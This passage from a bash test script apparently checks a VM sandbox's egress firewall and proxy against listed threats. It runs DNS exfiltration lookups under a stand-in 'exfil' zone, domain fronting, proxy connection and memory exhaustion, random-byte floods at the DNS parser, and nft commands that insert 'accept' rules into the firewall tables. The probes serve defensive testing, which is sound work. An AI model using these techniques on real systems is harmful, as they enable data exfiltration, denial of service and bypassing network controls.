check "t2-fronting: another HTTP Host behind an allowed SNI passes (the stated limit)" "HTTP/1.1" \
  "${result%% *}"

# t2-dns-exfil: "Encode data in DNS names under a wildcard rule (*.x.com)",
# Narrowed, not closed. The stated limit: names under allowed zones leave when
# the guest connects to them. A lookup alone sends nothing anywhere (D15).
out=$(probe "$M" lookup,secret.test.example txt,secret.test.example lookup,secret.exfil.example \
  resolver,1.1.1.1,secret.test.example)
sleep 1
check "t2-dns-exfil: a name under the wildcard gets a made-up address" "address 1" \
  "$(echo "$out" | of lookup,secret.test.example)"
check "t2-dns-exfil: another resolver does not answer" "nothing" \
  "$(echo "$out" | of resolver,1.1.1.1,secret.test.example)"
check "t2-dns-exfil: the resolver never saw the name that was only looked up" "0" \
  "$(grep -c -x 'secret.test.example' "$STATE.dns")"
check "t2-dns-exfil: nor the name outside the allowed zones" "0" "$(grep -c 'exfil' "$STATE.dns")"
probe "$M" tls,sent.test.example >/dev/null
check "t2-dns-exfil: a connect sends an allowed name upstream (the stated limit)" "1" \
  "$([ "$(grep -c -x 'sent.test.example' "$STATE.dns")" -ge 1 ] && echo 1 || echo 0)"

# t2-udp-icmp-ipv6: "Talk over UDP, ICMP or IPv6 from the guest", Blocked. A
# workload has no right to send ICMP, so the drop behind that is not reached
# from here.
out=$(probe "$M" udp,1.1.1.1,443 udp,100.64.0.1,443 udp,1.1.1.1,53 ping,1.1.1.1 \
  udp,2606:4700:4700::1111,443 tcp,2606:4700:4700::1111,443)
read_events "$M"
for job in udp,1.1.1.1,443 udp,100.64.0.1,443 udp,1.1.1.1,53 udp,2606:4700:4700::1111,443; do
  check "t2-udp-icmp-ipv6: $job gets nothing" "nothing" "$(echo "$out" | of "$job")"
done
check "t2-udp-icmp-ipv6: ICMP gets no reply" "no reply" "$(echo "$out" | of ping,1.1.1.1)"
check "t2-udp-icmp-ipv6: IPv6 does not connect" "ENETUNREACH" \
  "$(echo "$out" | of tcp,2606:4700:4700::1111,443)"
check "t2-udp-icmp-ipv6: a net.dropped event counts the UDP" "1" "$(python3 -I -c '
import json, sys
print(int(any(e["type"] == "net.dropped" and e["udp"] > 0 for e in map(json.loads, open(sys.argv[1])))))' "$STATE.events")"

# Every attack that had a canary as its target is over. The host writes to
# each now: a canary takes one connection, so a file that holds only this word
# shows that nothing reached it before, and its answer that it was there to be
# reached.
for t in "${targets[@]}"; do
  read -r addr name id <<<"$t"
  answer=$(echo ping | nc -N -w 1 "$addr" 443)
  sleep 0.2
  check "$id: the $name canary answers" "canary" "$answer"
  check "  ...and heard nothing from a machine" "ping" "$(cat "$STATE.$name")"
done

# t2-proxy-exhaust: "Exploit or exhaust the egress proxy", Narrowed, not
# closed: per-machine limits. Machine X asks for 150 connections and keeps
# what it gets, with hellos that never end. The proxy gives it 128, for at
# most 10 s each, and B is not held up.
X=$(new_machine) || give_up "no machine for t2-proxy-exhaust"
pid=$(proxy_pid)
group=/sys/fs/cgroup$(cut -d: -f3 "/proc/$pid/cgroup")
probe_start "$X" "$STATE.hold" hold,example.com,150
holder=$!
# B, while X holds. An allowed connection to the real site goes all the way:
# the proxy resolves, connects and passes bytes. A refused one, for a name that
# gives loopback, stays on this host. The fastest GET and the refused
# connection each have 2 s.
result=$(probe "$B" inturn,example.com,loop.test.example | of inturn,example.com,loop.test.example)
check "t2-proxy-exhaust: another machine gets out: 3 GETs, the fastest in under 2 s" \
  "200 200 200 under 2 s" "${result%%;*}"
check "t2-proxy-exhaust: and a connection that the proxy refuses ends in under 2 s" \
  "connected under 2 s" "${result#*; }"
wait "$holder"
read_events "$X"
check "t2-proxy-exhaust: one machine holds 128 connections: of 150, 22 are refused" "22" \
  "$(ev type=net.denied reason=too-many-connections)"
check "  ...and the 128 slow hellos are cut off" "128" "$(ev type=net.denied reason=hello-timeout)"
events "$B" >"$STATE.other"
# The two logs have the host's clock.
# The refused connection comes after the GETs, so its event inside the window
# also says that all three had ended while X held.
check "  ...and all of the other machine's connections were while they were held" "3 1" "$(python3 -I -c '
import json, sys
held, other = ([json.loads(l) for l in open(p) if l.strip()] for p in sys.argv[1:])
full = max(e["time"] for e in held if e.get("reason") == "too-many-connections")
cut = min(e["time"] for e in held if e.get("reason") == "hello-timeout")
during = [e for e in other if full <= e["time"] < cut]
print(sum(e["type"] == "net.allowed" and e["host"] == "example.com" for e in during),
      sum(e.get("host") == "loop.test.example" and e.get("reason") == "address-not-global"
          for e in during))' "$STATE.events" "$STATE.other")"
check "t2-proxy-exhaust: the proxy has a memory limit" "1" \
  "$([ "$(sudo cat "$group/memory.max")" -gt 0 ] 2>/dev/null && echo 1 || echo 0)"
check "t2-proxy-exhaust: it stayed under it" "1" \
  "$([ "$(sudo cat "$group/memory.peak")" -lt "$(sudo cat "$group/memory.max")" ] && echo 1 || echo 0)"
check "  ...with nothing killed for memory" "0" "$(sudo awk '$1 == "oom_kill" { print $2 }' "$group/memory.events")"
check "  ...and it is the same process" "$pid" "$(proxy_pid)"

# The same row, for memory. X fills 128 connections in both directions, and
# neither it nor the far side reads. Every byte that waits in the proxy counts
# against the one memory limit that all machines share, so X must stay inside
# the part of it that the host agent adds for one machine: 64 MiB.
used() { sudo cat "$group/memory.current"; }
before=$(used)
probe_start "$X" "$STATE.stall" stall,far.test.example,128,8000
staller=$!
after=$(used)
echo "     the proxy uses $((before >> 10)) KiB, and $((after >> 10)) KiB with the full machine"
result=$(probe "$B" get,example.com | of get,example.com)
check "t2-proxy-exhaust: a machine with 128 connections that nobody reads stays inside its 64 MiB" "1" \
  "$([ $((after - before)) -lt $((64 << 20)) ] && echo 1 || echo 0)"
check "  ...and another machine connects" "200" "$result"
check "  ...while they are held" "1" "$(kill -0 "$staller" 2>/dev/null && echo 1 || echo 0)"
wait "$staller"
check "  ...all 128 of them" "128 open" "$(output <"$STATE.stall" | of stall,far.test.example,128,8000)"
check "  ...with nothing killed for memory" "0" "$(sudo awk '$1 == "oom_kill" { print $2 }' "$group/memory.events")"
check "  ...and it is the same process" "$pid" "$(proxy_pid)"
api DELETE "/v1/machines/$X" >/dev/null

# t2-hostile-dns: the same row, with 5,000 packets of random bytes at the
# proxy's DNS parser. The machine that sends them may be stopped as a policy
# violation.
H=$(new_machine) || give_up "no machine for t2-hostile-dns"
probe "$H" garbage,100.64.0.1,5000 >/dev/null
read_events "$H"
check "t2-hostile-dns: the packets reached the proxy, which refused them" "1" \
  "$(seen type=net.denied reason=bad-query)"
check "t2-hostile-dns: the proxy is the same process" "$pid" "$(proxy_pid)"
info=$(api GET "/v1/machines/$H")
state=$(echo "$info" | field '["state"]')
[ "$state" = failed ] && [ "$(seen type=machine.failed)" = 1 ] &&
  grep -q '"reason": *"policy violation' "$STATE.events" && state=stopped
check "t2-hostile-dns: its machine runs on, or is stopped as a policy violation" "1" \
  "$(case $state in running | stopped) echo 1 ;; *) echo "$state" ;; esac)"
check "t2-hostile-dns: another machine still connects" "200" "$(probe "$B" get,example.com | of get,example.com)"
api DELETE "/v1/machines/$H" >/dev/null

# t8-flushed-table: "Another program flushes or changes sandpiper's firewall
# rules", Narrowed, not closed: a timer sees it, so machines may be open for
# up to one interval. Last, because it leaves the host degraded; the next
# daemon to start puts the table back.
base=$(dirname "$group")
vmm=
for p in $(sudo cat "$base/$M/cgroup.procs"); do
  [ "$(sudo readlink "/proc/$p/ns/net")" != "$(sudo readlink /proc/1/ns/net)" ] && { vmm=$p; break; }
done
[ -n "$vmm" ] || give_up "no process of machine A in a namespace of its own"
sudo nsenter -t "$vmm" -n nft add rule inet sandpiper input accept || give_up "cannot change A's table"
end=$((SECONDS + 15))
while [ "$SECONDS" -lt "$end" ]; do
  state=$(api GET "/v1/machines/$M" | field '["state"]')
  [ "$state" = failed ] && break
  sleep 0.1
done
check "t8-flushed-table: a changed machine table fails its machine within 15 s" "failed" "$state"
read_events "$M"
check "  ...saying why" "1" "$(ev type=machine.failed "reason=its firewall table changed")"
check "  ...and the other machine still connects" "200" "$(probe "$B" get,example.com | of get,example.com)"

sudo nft add rule inet sandpiper input counter accept || give_up "cannot change the host's table"
end=$((SECONDS + 15))
while [ "$SECONDS" -lt "$end" ]; do
  events "$B" >"$STATE.events"
  [ "$(seen type=net.down)" = 1 ] && break
done
check "t8-flushed-table: a changed host table takes the network away within 15 s" "1" "$(seen type=net.down)"
result=$(probe "$B" get,example.com | of get,example.com)
check "  ...so the machine cannot connect" "1" "$([ -n "$result" ] && [ "$result" != 200 ] && echo 1 || echo "$result")"
check "  ...and still runs" "ok|0" "$(run_in "$B" '{"cmd":["echo","ok"]}')"
check "  ...and no new machine starts" "503" \
  "$(api POST /v1/machines "{\"template\":\"node\"}" | status)"

if [ "$fails" -ne 0 ]; then
  echo "--- sandpiperd log"; sudo cat "$STATE.log"
  echo "$fails check(s) failed"; exit 1
fi
echo "all checks passed"
